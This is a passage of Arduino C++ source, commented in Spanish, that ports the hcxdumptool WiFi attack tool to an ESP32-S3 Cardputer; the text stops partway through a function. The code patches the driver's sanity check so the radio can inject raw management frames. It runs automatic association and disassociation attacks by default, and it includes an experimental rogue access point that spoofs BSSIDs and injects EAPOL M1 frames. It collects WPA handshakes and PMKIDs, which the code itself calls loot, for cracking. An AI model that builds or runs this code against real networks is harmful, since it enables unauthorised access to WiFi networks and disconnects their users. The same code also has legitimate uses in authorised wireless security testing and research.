/*===========================================================================*/
/* hcxdumptool — port a M5Stack Cardputer / Cardputer ADV (ESP32-S3)         */
/* Milestone 1: captura pasiva 2.4 GHz (beacons/probes) -> PCAPNG en microSD  */
/*===========================================================================*/
#include <Arduino.h>
#include <string.h>
#include <FS.h>
#include <SD.h>
#include <SPI.h>
#include <M5Cardputer.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_timer.h>
#include <freertos/FreeRTOS.h>
#include <freertos/queue.h>

#include "pcapng_writer.h"
#include "eapol.h"
#include "attack.h"
#include "ieparse.h"

/*---------------------------------------------------------------------------*/
/* Parche n0xa/ESP32Marauder: sobrescribe el sanity check del driver WiFi     */
/* para permitir TX de tramas 802.11 "no estándar" (deauth, assoc, ...).      */
/* Requiere el flag de linker -Wl,-z,muldefs (ver platformio.ini).            */
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3)
{
    static int logcount = 0;
    if (logcount < 8) {
        Serial.printf("[sanity] arg=%d (0x%04x) arg2=%d arg3=%d\n",
                      (int)arg, (unsigned)(arg & 0xffff), (int)arg2, (int)arg3);
        logcount++;
    }
    /* n0xa magic 31337 (0x7A69) */
    if (arg == 31337) return 1;
    return 0;
}

/*---------------------------------------------------------------------------*/
/* SD card (SPI / FSPI) — Cardputer family pinout (Cardputer y Cardputer ADV */
/* comparten estos pines; la pantalla va en SPI3 y no interfiere).           */
#define SD_SCK   40
#define SD_MISO  39
#define SD_MOSI  14
#define SD_CS    12

#define SNAPLEN          1024   /* pcapng snap length (bytes) */
#define RX_QUEUE_LEN     48    /* holgura de ráfaga (48 * sizeof(rx_pkt_t)) */
#define RX_QUEUE_RESERVE 8     /* slots reservados para EAPOL/assoc (no low-prio) */
#define CHANNEL_DWELL_MS 250    /* tiempo por canal */
#define CHANNEL_HOLD_MAX_MS 12000 /* tope duro de permanencia en un canal */
#define CHANNEL_MIN      1
#define CHANNEL_MAX      13     /* 2.4 GHz, incluye 12/13 (UE) */
#define FLUSH_EVERY      64     /* flush a SD cada N paquetes */

/* Secuencia de canal ponderada: prioriza los canales no solapados 1/6/11. */
static const uint8_t CH_SEQ[] = {1,6,11, 2, 1,6,11, 3, 1,6,11, 4, 1,6,11, 5,
                                 1,6,11, 7, 1,6,11, 8, 1,6,11, 9, 1,6,11, 10,
                                 1,6,11, 12, 1,6,11, 13};

#define SEEN_MAX         128    /* dedup de BSSIDs vistos (log de "nuevo AP") */
#define BEACON_PREFILTER_MAX 256 /* BSSIDs ya encolados (prefiltro local en rxCallback, anillo FIFO) */

/* Panel ST7789V2 nativo 135x240 + offset_rotation=1 => setRotation(0) = landscape 240x135 */
#define DISPLAY_ROTATION 0

/* Directorio en la microSD donde se guardan las capturas */
#define CAPTURE_DIR "/hcxdumptool-esp32"

/*---------------------------------------------------------------------------*/
/* AP-LESS real (rogue AP) — EXPERIMENTAL.                                   */
/*                                                                           */
/* 0 = desactivado (default): el binario NO hace rogue AP.                   */
/* 1 = activa la respuesta a clientes (probe/auth/assoc + EAPOL M1).         */
/*                                                                           */
/* ✔️ La inyección de la trama de DATOS (EAPOL M1, addr2 = BSSID spoofeado)  */
/* está verificada en hardware (ESP32-S3): un cliente asociado responde M2.  */
/* Sigue siendo EXPERIMENTAL y desactivada por default. Ver también README.  */
/*---------------------------------------------------------------------------*/
#ifndef APLESS_ROGUE_AP
#define APLESS_ROGUE_AP 0
#endif

/* Ataque automático (auth+assoc+disassoc): 1 = activo (default), 0 = pasivo 100%. */
#ifndef AUTO_ATTACK
#define AUTO_ATTACK 1
#endif

/*---------------------------------------------------------------------------*/
struct rx_pkt_t {
    uint64_t ts_us;     /* esp_timer_get_time() en microsegundos */
    uint16_t freq_mhz;
    int8_t   rssi;
    uint16_t len;
    bool     is_tx;     /* true: trama TX inyectada (radiotap sin FCS) */
    uint8_t  data[SNAPLEN];
};

static QueueHandle_t s_rxQueue = nullptr;
static fs::File s_outFile;
static bool     s_captureOpened = false;   /* apertura perezosa del pcapng */
static volatile bool s_stopCapture = false; /* cierre limpio pedido por tecla ('q') */
static uint8_t  s_ifaceMac[6] = {0};       /* MAC leída en setup(), usada por writerTask */

static uint32_t s_rxCount     = 0;
static uint32_t s_beaconCount = 0;
static uint32_t s_probeCount  = 0;
static uint32_t s_eapolCount  = 0;
static uint32_t s_dropped     = 0;
static uint32_t s_writeErr    = 0;
static uint32_t s_txOk        = 0;
static uint32_t s_txFail      = 0;
/* AP tracking + ataque automático (estilo hcxdumptool) */
#define AP_MAX 64
#define AP_CLIENTS_MAX 4    /* clientes asociados por AP (dedup, FIFO) */
/* presupuesto de ataque por AP: se deja de re-atacar tras ATTACK_BUDGET_MAX
 * intentos o cuando ya entregó botín; el contador se resetea cada
 * ATTACK_BUDGET_RESET_MS sin atacar ese AP. */
#define ATTACK_BUDGET_MAX      20
#define ATTACK_BUDGET_RESET_MS 600000   /* 10 min */
#define DEAUTH_REASON 7                 /* Class 3 frame from nonassociated STA */
struct ap_entry_t {
    uint8_t  mac[6];
    uint8_t  channel;
    bool     is_psk;
    bool     mfp_required;
    uint8_t  essid[33];
    uint8_t  essid_len;
    uint32_t last_attack;
    uint32_t last_seen_ms;
    uint32_t last_disassoc;
    uint8_t  clients[AP_CLIENTS_MAX][6];  /* clientes vistos asociados a este BSSID */
    uint8_t  client_count;
    uint8_t  gcs[4];       /* RSN group cipher suite (00-0F-AC-XX) */
    uint8_t  pcs[4];       /* RSN pairwise cipher suite */
    uint8_t  akm[4];       /* RSN AKM suite */
    bool     has_rsn;      /* ¿se parsearon los selectores del beacon? */
    uint16_t attack_count; /* intentos en la ventana de presupuesto */
    bool     got_loot;     /* ya entregó PMKID o handshake */
};
static ap_entry_t s_aps[AP_MAX];
static int     s_apCount = 0;
static uint8_t s_attackClientMac[6] = {0};

/* hold de canal: al ver EAPOL, quedarnos en el canal para capturar M2/M3/M4 */
static volatile bool     s_holdChannel = false;
static volatile uint32_t s_holdUntil = 0;
static volatile uint32_t s_holdStart = 0;

/* arma/extiende el hold de canal. Llamar SOLO ante progreso real (cliente
 * nuevo, M1 enviado o mensaje de handshake nuevo). El tope duro
 * CHANNEL_HOLD_MAX_MS se aplica en loop(). */
static void rogueHoldChannel(uint32_t dur)
{
    uint32_t now = millis();
    if (!s_holdChannel) s_holdStart = now;
    s_holdChannel = true;
    s_holdUntil = now + dur;
}

#if APLESS_ROGUE_AP
/* Rogue AP (AP-less real): estado y plantillas. Ver APLESS_ROGUE_AP arriba. */
static uint8_t  s_rogueBssid[6]  = {0};
static uint8_t  s_rogueAnonce[32] = {0};
static uint16_t s_rogueReplay = 0;
static uint8_t  s_m1wpa1[128] = {0};
static uint8_t  s_m1wpa2[128] = {0};
static size_t   s_m1wpa1Len = 0;
static size_t   s_m1wpa2Len = 0;

/* estado mínimo por cliente (MAC, SSID, variante de seguridad) + cooldowns */
#define ROGUE_CLIENT_MAX 64
#define ROGUE_RESP_COOLDOWN_MS 1000   /* probe y auth */
#define ROGUE_M1_COOLDOWN_MS   2000   /* M1 (y assoc resp) */
#define ROGUE_M1_MAX_PER_MIN   3      /* cap de M1 por cliente */
#define ROGUE_M1_WINDOW_MS     60000  /* ventana del cap (1 min) */
struct rogue_client_t {
    uint8_t mac[6];
    uint8_t essid[33];
    uint8_t essid_len;
    uint8_t variant;   /* 0=desconocido, 1=WPA1, 2=WPA2 */
    uint32_t last_probe_ms;
    uint32_t last_auth_ms;
    uint32_t last_assoc_ms;
    uint32_t last_m1_ms;
    uint32_t last_seen_ms;
    uint8_t  m1_count;
    uint32_t m1_window_ms;
};
static rogue_client_t s_rogueClients[ROGUE_CLIENT_MAX];
static int s_rogueClientCount = 0;

/* contadores de pantalla */
static uint32_t s_rogueProbeResp = 0;
static uint32_t s_rogueAuthResp  = 0;
static uint32_t s_rogueAssocResp = 0;
static uint32_t s_rogueM1        = 0;

/* ring buffer de return codes esp_wifi_80211_tx (drenado en loop()) */
#define ROGUE_TXLOG_MAX 64
struct rogue_txlog_t {
    uint8_t kind;   /* 0=probe, 1=auth, 2=assoc, 3=m1 */
    int     rc;     /* esp_err_t */
};
static rogue_txlog_t s_rogueTxLog[ROGUE_TXLOG_MAX];
static volatile int  s_rogueTxLogW = 0;
static volatile int  s_rogueTxLogR = 0;
#endif /* APLESS_ROGUE_AP */

/* pantalla: se apaga a los 30s sin actividad, se enciende con cualquier tecla */
static bool     s_screenOn = true;
static uint32_t s_lastActivity = 0;
static volatile uint8_t  s_channel   = CHANNEL_MIN;
static uint32_t s_channelTime[CHANNEL_MAX + 1] = {0};  /* ms por canal (1..13) */
static String s_filename;

/* dedup de BSSID para no spamear "nuevo AP" por cada beacon */
static uint8_t  s_seenBssid[SEEN_MAX][6];
static uint16_t s_seenCount = 0;

/* dedup de MACs de clientes (contador de CLIENTs) */
#define CLIENT_MAX 256
static uint8_t  s_seenClient[CLIENT_MAX][6];
static uint16_t s_clientCount = 0;

/* dedup del log EAPOL: no spamear reintentos del mismo par AP+cliente+handshake */
#define EAPOL_LOG_MAX 64
struct eapol_log_key_t {
    uint8_t ap[6];
    uint8_t client[6];
    uint8_t hs;
};
static eapol_log_key_t s_eapolLog[EAPOL_LOG_MAX];
static int s_eapolLogCount = 0;

static bool eapolAlreadyLogged(const uint8_t *ap, const uint8_t *client, uint8_t hs)
{
    for (int i = 0; i < s_eapolLogCount; i++) {
        if (s_eapolLog[i].hs == hs &&
            memcmp(s_eapolLog[i].ap, ap, 6) == 0 &&
            memcmp(s_eapolLog[i].client, client, 6) == 0) return true;
    }
    if (s_eapolLogCount < EAPOL_LOG_MAX) {
        memcpy(s_eapolLog[s_eapolLogCount].ap, ap, 6);
        memcpy(s_eapolLog[s_eapolLogCount].client, client, 6);
        s_eapolLog[s_eapolLogCount].hs = hs;
        s_eapolLogCount++;
    }
    return false;
}

/* ataques dirigidos: al AP (assoc/PMKID) y a los clientes (disassoc) */
static uint32_t s_apAtkCount  = 0;
static uint32_t s_cliAtkCount = 0;

/* "Botín" usable (solo sobre tramas RX, nunca sobre el M1 que inyectamos):
 * pares AP+cliente que llegaron a M2 y APs que entregaron PMKID. */
#define LOOT_HS_MAX 64
struct hs_pair_t {
    uint8_t ap[6];
    uint8_t client[6];
};
static hs_pair_t s_hsSeen[LOOT_HS_MAX];
static int      s_hsSeenCount = 0;
static uint32_t s_handshakeCount = 0;

#define LOOT_PMKID_MAX 64
static uint8_t  s_pmkidAp[LOOT_PMKID_MAX][6];
static int      s_pmkidApCount = 0;
static uint32_t s_pmkidCount = 0;

/* Progreso del handshake por par (AP, cliente): bits de los mensajes vistos.
 * M1=0x1, M2=0x2, M3=0x4, M4=0x8. Solo alimenta el contador de la UI
 * (s_handshakeCount); es independiente del dedup de escritura del pcapng. */
struct hs_prog_t {
    uint8_t ap[6];
    uint8_t client[6];
    uint8_t mask;
};
static hs_prog_t s_hsProg[LOOT_HS_MAX];
static int       s_hsProgCount = 0;

static hs_prog_t *findHsProg(const uint8_t *ap, const uint8_t *client)
{
    for (int i = 0; i < s_hsProgCount; i++) {
        if (memcmp(s_hsProg[i].ap, ap, 6) == 0 &&
            memcmp(s_hsProg[i].client, client, 6) == 0) return &s_hsProg[i];
    }
    return nullptr;
}

/* Devuelve el slot del par, creándolo si hace falta. Si la tabla se llena
 * (LOOT_HS_MAX), deja de trackear pares nuevos, igual que el resto del botín. */
static hs_prog_t *getHsProg(const uint8_t *ap, const uint8_t *client)
{
    hs_prog_t *p = findHsProg(ap, client);
    if (p) return p;
    if (s_hsProgCount >= LOOT_HS_MAX) return nullptr;
    p = &s_hsProg[s_hsProgCount++];
    memcpy(p->ap, ap, 6);
    memcpy(p->client, client, 6);
    p->mask = 0;
    return p;
}

/* marca el AP como "con botín" para cortar su ataque (definida más abajo) */
static void markApLoot(const uint8_t *ap_mac);

/* Cuenta botín sobre tramas RX de EAPOL. Independiente del dedup de log. */
static void countLoot(const rx_pkt_t &pkt)
{
    hcxpcap::eapol_info_t info;
    if (!hcxpcap::parseEapol(pkt.data, pkt.len, info)) return;

    /* Registrar el bit del mensaje (1..4) ANTES del filtro is_tx: el M1 rogue
     * inyectado llega con is_tx=true y debe marcar su bit M1. */
    if (info.handshake >= 1 && info.handshake <= 4) {
        hs_prog_t *prog = getHsProg(info.mac_ap, info.mac_client);
        if (prog) prog->mask |= (uint8_t)(1u << (info.handshake - 1));
    }

    if (pkt.is_tx) return;   /* los frames que transmitimos NO son botín propio */

    /* Pares crackeables: (M1|M3) y (M2|M4), la regla de pares de hcxpcapngtool
     * (M12/M14/M32/M34). Dedup por AP+cliente vía s_hsSeen. Solo es el número
     * de la UI: no llama markApLoot ni toca got_loot/attack_count. */
    hs_prog_t *prog = findHsProg(info.mac_ap, info.mac_client);
    if (prog && (prog->mask & 0x5) != 0 && (prog->mask & 0xA) != 0) {
        bool seen = false;
        for (int i = 0; i < s_hsSeenCount; i++) {
            if (memcmp(s_hsSeen[i].ap, info.mac_ap, 6) == 0 &&
                memcmp(s_hsSeen[i].client, info.mac_client, 6) == 0) {
                seen = true;
                break;
            }
        }
        if (!seen) {
            if (s_hsSeenCount < LOOT_HS_MAX) {
                memcpy(s_hsSeen[s_hsSeenCount].ap, info.mac_ap, 6);
                memcpy(s_hsSeen[s_hsSeenCount].client, info.mac_client, 6);
                s_hsSeenCount++;
            }
            s_handshakeCount++;
        }
    }

    /* APs distintos que entregaron PMKID (dedup por mac_ap) */
    if (info.has_pmkid) {
        bool seen = false;
        for (int i = 0; i < s_pmkidApCount; i++) {
            if (memcmp(s_pmkidAp[i], info.mac_ap, 6) == 0) {
                seen = true;
                break;
            }
        }
        if (!seen) {
            if (s_pmkidApCount < LOOT_PMKID_MAX) {
                memcpy(s_pmkidAp[s_pmkidApCount], info.mac_ap, 6);
                s_pmkidApCount++;
            }
            s_pmkidCount++;
        }
        markApLoot(info.mac_ap);
    }
}

/*---------------------------------------------------------------------------*/
static uint16_t channelToFreq(uint8_t ch)
{
    if (ch == 14) return 2484;
    if (ch >= 1 && ch <= 13) return (uint16_t)(2412 + (ch - 1) * 5);
    return 2412;
}

static const char *subtypeName(uint8_t fc0)
{
    uint8_t type = (fc0 >> 2) & 0x03;
    uint8_t sub  = (fc0 >> 4) & 0x0F;
    if (type != 0) return "DATA/CTL";
    switch (sub) {
        case 0x0: return "ASSOC_REQ";
        case 0x1: return "ASSOC_RESP";
        case 0x4: return "PROBE_REQ";
        case 0x5: return "PROBE_RESP";
        case 0x8: return "BEACON";
        case 0xa: return "DISASSOC";
        case 0xb: return "AUTH";
        case 0xc: return "DEAUTH";
        default:  return "MGMT?";
    }
}

static void macToStr(const uint8_t *m, char *out)
{
    sprintf(out, "%02x:%02x:%02x:%02x:%02x:%02x",
            m[0], m[1], m[2], m[3], m[4], m[5]);
}


static bool bssidSeen(const uint8_t *bssid)
{
    for (uint16_t i = 0; i < s_seenCount; i++) {
        if (memcmp(s_seenBssid[i], bssid, 6) == 0) return true;
    }
    return false;
}

static void rememberBssid(const uint8_t *bssid)
{
    if (s_seenCount < SEEN_MAX) {
        memcpy(s_seenBssid[s_seenCount], bssid, 6);
        s_seenCount++;
    }
}

/*---------------------------------------------------------------------------*/
/* Rogue AP (AP-less real): respuesta en el contexto RX, sin Serial.        */
/*---------------------------------------------------------------------------*/
#if APLESS_ROGUE_AP

/* encola un return code de esp_wifi_80211_tx; el texto se imprime en loop() */
static void rogueLogTx(uint8_t kind, int rc)
{
    int next = (s_rogueTxLogW + 1) % ROGUE_TXLOG_MAX;
    if (next == s_rogueTxLogR) return;   /* ring lleno: descartar */
    s_rogueTxLog[s_rogueTxLogW].kind = kind;
    s_rogueTxLog[s_rogueTxLogW].rc   = rc;
    s_rogueTxLogW = next;
}


/* Maneja probe/auth/assoc de clientes y responde como el AP. TX rápido,
 * en el contexto RX (NO en loop() con cadencia de 2s). */
static void rogueApHandleFrame(const uint8_t *frame, uint16_t len)
{
    if (frame == nullptr || len < 24) return;
    uint8_t type = (frame[0] >> 2) & 0x03;
    if (type != 0) return;   /* solo gestión */
    uint8_t subtype = (frame[0] >> 4) & 0x0F;

    /* solo tramas iniciadas por un cliente (addr2 = cliente) */
    if (subtype != 0x4 && subtype != 0xb && subtype != 0x0 && subtype != 0x2) return;

    const uint8_t *client = frame + 10;   /* addr2 = cliente */
    uint32_t now = millis();

    /* lookup-or-create de la entrada del cliente (LRU simple si la tabla está
     * llena) y actualización de last_seen_ms. */
    rogue_client_t *cl = nullptr;
    for (int i = 0; i < s_rogueClientCount; i++) {
        if (memcmp(s_rogueClients[i].mac, client, 6) == 0) {
            cl = &s_rogueClients[i];
            break;
        }
    }
    bool isNew = false;
    if (cl == nullptr) {
        if (s_rogueClientCount < ROGUE_CLIENT_MAX) {
            cl = &s_rogueClients[s_rogueClientCount++];
        } else {
            /* evictar la entrada con last_seen_ms más viejo */
            int oldest = 0;
            for (int i = 1; i < ROGUE_CLIENT_MAX; i++) {
                if (s_rogueClients[i].last_seen_ms < s_rogueClients[oldest].last_seen_ms)
                    oldest = i;
            }
            cl = &s_rogueClients[oldest];
        }
        memset(cl, 0, sizeof(*cl));
        memcpy(cl->mac, client, 6);
        isNew = true;
    }
    cl->last_seen_ms = now;

    /* progreso real: un cliente nuevo justifica quedarse en el canal */
    if (isNew) rogueHoldChannel(5000);

    uint8_t buf[160];

    if (subtype == 0x4) {
        /* probe request dirigido a un SSID -> probe response (con cooldown) */
        char ssid[33];
        int slen = hcxpcap::extractSsid(frame, len, subtype, ssid, sizeof(ssid));
        if (slen <= 0) return;
        if (now - cl->last_probe_ms < ROGUE_RESP_COOLDOWN_MS) return;
        cl->last_probe_ms = now;

        size_t h = hcxpcap::buildMgmtHdr(buf, 0x5, client, s_rogueBssid, s_rogueBssid);
        size_t b = hcxpcap::buildProbeResp(buf + h, (const uint8_t *)ssid,
                                           (uint8_t)slen, s_channel);
        int rc = esp_wifi_80211_tx(WIFI_IF_STA, buf, h + b, false);
        rogueLogTx(0, rc);
        s_rogueProbeResp++;
    } else if (subtype == 0xb) {
        /* auth (open) -> auth response (con cooldown) */
        if (now - cl->last_auth_ms < ROGUE_RESP_COOLDOWN_MS) return;
        cl->last_auth_ms = now;

        size_t h = hcxpcap::buildMgmtHdr(buf, 0xb, client, s_rogueBssid, s_rogueBssid);
        size_t b = hcxpcap::buildAuthResp(buf + h);
        int rc = esp_wifi_80211_tx(WIFI_IF_STA, buf, h + b, false);
        rogueLogTx(1, rc);
        s_rogueAuthResp++;
    } else if (subtype == 0x0 || subtype == 0x2) {
        /* (re)assoc request -> assoc response + EAPOL M1 (WPA1 vs WPA2) */
        uint8_t variant = hcxpcap::assocReqVariant(frame, len);

        /* assoc resp con cooldown (ROGUE_M1_COOLDOWN_MS) */
        if (now - cl->last_assoc_ms >= ROGUE_M1_COOLDOWN_MS) {
            cl->last_assoc_ms = now;
            size_t h = hcxpcap::buildMgmtHdr(buf, 0x1, client, s_rogueBssid, s_rogueBssid);
            size_t b = hcxpcap::buildAssocResp(buf + h);
            int rc = esp_wifi_80211_tx(WIFI_IF_STA, buf, h + b, false);
            rogueLogTx(2, rc);
            s_rogueAssocResp++;
        }

        /* EAPOL M1 como trama de DATOS (addr2 = BSSID spoofeado).
         * ✔️ inyección de datos verificada en hardware (ESP32-S3).
         * Cooldown + cap: máx ROGUE_M1_MAX_PER_MIN M1 por minuto y cliente. */
        if (now - cl->last_m1_ms >= ROGUE_M1_COOLDOWN_MS) {
            if (now - cl->m1_window_ms >= ROGUE_M1_WINDOW_MS) {
                cl->m1_window_ms = now;
                cl->m1_count = 0;
            }
            if (cl->m1_count < ROGUE_M1_MAX_PER_MIN) {
                cl->last_m1_ms = now;
                cl->m1_count++;

                uint8_t m1buf[160];
                size_t mh = hcxpcap::buildDataHdr(m1buf, client, s_rogueBssid, s_rogueBssid);
                const uint8_t *tmpl = (variant == 1) ? s_m1wpa1 : s_m1wpa2;
                size_t tl = (variant == 1) ? s_m1wpa1Len : s_m1wpa2Len;
                memcpy(m1buf + mh, tmpl, tl);
                int rc2 = esp_wifi_80211_tx(WIFI_IF_STA, m1buf, mh + tl, false);
                rogueLogTx(3, rc2);
                s_rogueM1++;

                /* progreso real: se envió un M1 -> re-armar el hold */
                rogueHoldChannel(5000);

                /* Guardar también el M1 (TX) en el pcapng: si el cliente
                 * responde M2, hcxpcapngtool necesita el ANonce de nuestro
                 * M1 para validar el handshake. Solo si rc==0. */
                if (rc2 == ESP_OK) {
                    rx_pkt_t pkt;
                    pkt.ts_us    = (uint64_t)esp_timer_get_time();
                    pkt.freq_mhz = channelToFreq(s_channel);
                    pkt.rssi     = 0;
                    pkt.len      = (uint16_t)(mh + tl);
                    pkt.is_tx    = true;
                    memcpy(pkt.data, m1buf, mh + tl);
                    if (xQueueSend(s_rxQueue, &pkt, 0) != pdTRUE) {
                        s_dropped++;
                    }
                }
            }
        }

        /* actualizar variante/SSID del cliente */
        cl->variant = variant;
        char ssid[33];
        int slen = hcxpcap::extractSsid(frame, len, subtype, ssid, sizeof(ssid));
        if (slen > 0 && slen < (int)sizeof(cl->essid)) {
            memcpy(cl->essid, ssid, slen);
            cl->essid_len = (uint8_t)slen;
        }
    }
}
#endif /* APLESS_ROGUE_AP */

/*---------------------------------------------------------------------------*/
/* Promiscuous RX: called from the WiFi task. NO hacer Serial aquí.           */
static void rxCallback(void *buf, wifi_promiscuous_pkt_type_t type)
{
    wifi_promiscuous_pkt_t *ppkt = (wifi_promiscuous_pkt_t *)buf;
    if (ppkt == nullptr) return;

    if (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA) return;

    uint16_t len = (uint16_t)ppkt->rx_ctrl.sig_len;
    if (len < 2 || len > SNAPLEN) return;

    const uint8_t *frame = ppkt->payload;
    uint8_t fc0 = frame[0];
    uint8_t subtype = (fc0 >> 4) & 0x0F;

#if APLESS_ROGUE_AP
    /* respuesta rogue AP (probe/auth/assoc + M1): TX rápido en contexto RX */
    if (type == WIFI_PKT_MGMT) rogueApHandleFrame(frame, len);
#endif

    /* Clasificación con prioridad de encolado:
     * - alto (SIEMPRE): EAPOL y (re)assoc req.
     * - bajo (con reserva): beacon y probe-resp. Se descartan si no queda
     *   holgura por encima de RX_QUEUE_RESERVE, para que una ráfaga de beacons
     *   no starvee el handshake. */
    bool want    = false;
    bool lowPrio = false;

    if (type == WIFI_PKT_MGMT) {
        if (subtype == 0x8) {
            s_beaconCount++;
            lowPrio = true;
            /* Prefiltro local: solo el PRIMER beacon de cada BSSID se encola,
             * para no saturar la cola RX. Set estático y LOCAL a rxCallback
             * (anillo FIFO, sin techo que deje de registrar). No toca
             * bssidWritten del writer para no meter una carrera entre tasks. */
            static uint8_t  rxBeaconSeen[BEACON_PREFILTER_MAX][6];
            static uint16_t rxBeaconSeenCount = 0;   /* ocupadas (0..MAX) */
            static uint16_t rxBeaconSeenHead  = 0;   /* próxima posición (ring) */
            if (len >= 22) {
                const uint8_t *bssid = frame + 16;
                bool known = false;
                for (uint16_t k = 0; k < rxBeaconSeenCount; k++) {
                    if (memcmp(rxBeaconSeen[k], bssid, 6) == 0) { known = true; break; }
                }
                if (!known) {
                    /* registrar SIEMPRE; si la tabla está llena, sobrescribir
                     * la entrada más vieja (FIFO con módulo). */
                    memcpy(rxBeaconSeen[rxBeaconSeenHead], bssid, 6);
                    rxBeaconSeenHead = (uint16_t)((rxBeaconSeenHead + 1) % BEACON_PREFILTER_MAX);
                    if (rxBeaconSeenCount < BEACON_PREFILTER_MAX) rxBeaconSeenCount++;
                    want = true;
                }
            }
        } else if (subtype == 0x5) {
            /* probe resp: baja prioridad (el writer la deduplica por BSSID) */
            want = true;
            lowPrio = true;
            s_probeCount++;
        } else if (subtype == 0x4) {
            /* probe req: encolar siempre (tracking de clientes para el ataque) */
            want = true;
            s_probeCount++;
        } else if (subtype == 0x0 || subtype == 0x2) {
            /* assoc req / reassoc req: PMKID del cliente (AP-less desde cliente) */
            want = true;
        }
    } else if (type == WIFI_PKT_DATA) {
        /* capturar tramas EAPOL (4-way handshake / PMKID): encolar SIEMPRE */
        if (hcxpcap::isEapolFrame(frame, len)) {
            want = true;
            s_eapolCount++;
        }
    }
    if (!want) return;

    /* reserva para EAPOL/assoc: los low-prio se descartan si no hay holgura */
    if (lowPrio && uxQueueSpacesAvailable(s_rxQueue) <= RX_QUEUE_RESERVE) {
        s_dropped++;
        return;
    }

    rx_pkt_t pkt;
    pkt.ts_us    = (uint64_t)esp_timer_get_time();
    pkt.freq_mhz = channelToFreq(s_channel);
    pkt.rssi     = (int8_t)ppkt->rx_ctrl.rssi;
    pkt.len      = len;
    pkt.is_tx    = false;
    memcpy(pkt.data, frame, len);

    if (xQueueSend(s_rxQueue, &pkt, 0) != pdTRUE) {
        s_dropped++;
    }
}

/*---------------------------------------------------------------------------*/
static bool fileWrite(const uint8_t *data, size_t len, void *ctx)
{
    fs::File *f = (fs::File *)ctx;
    return f->write(data, len) == len;
}

/* Log detallado (throttled) de una trama capturada */
static void logPacketDetail(const rx_pkt_t &pkt)
{
    uint8_t fc0 = pkt.data[0];
    uint8_t subtype = (fc0 >> 4) & 0x0F;
    char a2[18] = {0};
    char a3[18] = {0};
    if (pkt.len >= 16) macToStr(pkt.data + 10, a2);
    if (pkt.len >= 22) macToStr(pkt.data + 16, a3);

    char ssid[33] = {0};
    int slen = hcxpcap::extractSsid(pkt.data, pkt.len, subtype, ssid, sizeof(ssid));

    Serial.printf("  [%s] ch=%d rssi=%d len=%u ta=%s",
                  subtypeName(fc0), s_channel, pkt.rssi, pkt.len, a2);
    if (slen >= 0) {
        /* escapar no imprimibles */
        Serial.printf(" ssid=");
        for (int i = 0; ssid[i]; i++) {
            unsigned char c = (unsigned char)ssid[i];
            if (c >= 0x20 && c < 0x7f) Serial.write(c);
            else Serial.printf("\\x%02x", c);
        }
    }
    Serial.println();
}

/* Log "nuevo AP" la primera vez que se ve un BSSID en un beacon */
static void logNewAp(const rx_pkt_t &pkt)
{
    uint8_t fc0 = pkt.data[0];
    uint8_t subtype = (fc0 >> 4) & 0x0F;
    if (subtype != 0x8) return;
    if (pkt.len < 22) return;

    const uint8_t *bssid = pkt.data + 16;
    if (bssidSeen(bssid)) return;
    rememberBssid(bssid);

    char b[18] = {0};
    macToStr(bssid, b);
    char ssid[33] = {0};
    int slen = hcxpcap::extractSsid(pkt.data, pkt.len, subtype, ssid, sizeof(ssid));

    Serial.printf("  NEW AP: bssid=%s ch=%d rssi=%d", b, s_channel, pkt.rssi);
    if (slen >= 0) {
        Serial.printf(" ssid=");
        for (int i = 0; ssid[i]; i++) {
            unsigned char c = (unsigned char)ssid[i];
            if (c >= 0x20 && c < 0x7f) Serial.write(c);
            else Serial.printf("\\x%02x", c);
        }
    }
    Serial.println();
}

/* Log EAPOL (M1-M4, PMKID) — solo si la trama es EAPOL */
static void logEapol(const rx_pkt_t &pkt)
{
    hcxpcap::eapol_info_t info;
    if (!hcxpcap::parseEapol(pkt.data, pkt.len, info)) return;

    /* dedup: no spamear reintentos del mismo par AP+cliente+handshake */
    if (eapolAlreadyLogged(info.mac_ap, info.mac_client, (uint8_t)info.handshake)) return;

    /* mantener el canal SOLO ante un mensaje de handshake nuevo
     * (acotado por CHANNEL_HOLD_MAX_MS en loop()). */
    rogueHoldChannel(12000);

    char ap[18] = {0};
    char cli[18] = {0};
    macToStr(info.mac_ap, ap);
    macToStr(info.mac_client, cli);
    Serial.printf("  EAPOL M%d ap=%s cli=%s rc=%llu", info.handshake, ap, cli,
                  (unsigned long long)info.replay_count);
    if (info.has_pmkid) {
        Serial.printf(" PMKID=");
        for (int i = 0; i < 16; i++) Serial.printf("%02x", info.pmkid[i]);
    }
    Serial.println();
}

/*---------------------------------------------------------------------------*/
/* Inyección: TX de tramas 802.11 crudas via esp_wifi_80211_tx (API interna). */
static void txDoneCb(const esp_80211_tx_info_t *info)
{
    if (info == nullptr) return;
    if (info->tx_status == WIFI_SEND_SUCCESS) s_txOk++;
    else s_txFail++;
}

/*---------------------------------------------------------------------------*/
/* AP tracking + detección de PSK (para el ataque automático)                 */
static uint8_t freqToChannel(uint16_t freq)
{
    if (freq >= 2412 && freq <= 2472) return (uint8_t)((freq - 2412) / 5 + 1);
    if (freq == 2484) return 14;
    return 0;
}




/* loguear el PMKID del cliente (association/reassociation request) */
static void logClientPmkid(const rx_pkt_t &pkt)
{
    uint8_t subtype = (pkt.data[0] >> 4) & 0x0F;
    if (subtype != 0x0 && subtype != 0x2) return;
    uint8_t pmkid[16];
    if (!hcxpcap::extractPmkidFromAssoc(pkt.data, pkt.len, pmkid)) return;

    char ap[18] = {0};
    char cli[18] = {0};
    macToStr(pkt.data + 4, ap);    /* addr1 = AP lejano */
    macToStr(pkt.data + 10, cli);  /* addr2 = cliente */
    Serial.printf("  PMKID-CLIENT ap=%s cli=%s pmkid=", ap, cli);
    for (int i = 0; i < 16; i++) Serial.printf("%02x", pmkid[i]);
    Serial.println();
}

static ap_entry_t *findAp(const uint8_t *mac)
{
    for (int i = 0; i < s_apCount; i++) {
        if (memcmp(s_aps[i].mac, mac, 6) == 0) return &s_aps[i];
    }
    ap_entry_t *ap;
    if (s_apCount < AP_MAX) {
        ap = &s_aps[s_apCount++];
    } else {
        /* tabla llena: evictar la entrada con last_seen_ms más viejo (LRU) */
        int oldest = 0;
        for (int i = 1; i < AP_MAX; i++) {
            if (s_aps[i].last_seen_ms < s_aps[oldest].last_seen_ms) oldest = i;
        }
        ap = &s_aps[oldest];
    }
    memset(ap, 0, sizeof(*ap));
    memcpy(ap->mac, mac, 6);
    return ap;
}

/* lookup sin crear entrada: para asociar clientes a APs ya vistos (beacons). */
static ap_entry_t *findApExisting(const uint8_t *mac)
{
